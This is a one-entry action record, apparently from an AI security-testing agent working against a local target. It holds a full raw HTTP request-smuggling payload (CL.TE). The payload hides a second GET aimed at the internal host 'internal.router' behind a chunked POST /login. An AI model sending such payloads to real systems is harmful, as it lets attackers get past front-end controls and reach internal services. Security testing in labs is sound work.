# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"CL.TE 尾部投放带内部 vhost 的第二请求, 看能否让下游接收 Host: internal.router","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":3000,"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nGET /devices/wifi_chipset/status HTTP/1.1\r\nHost: internal.router\r\nUser-Agent: curl/7.74.0\r\nAccept: */*\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":8},"identifier":"clte_internal_vhost_tail"}
```

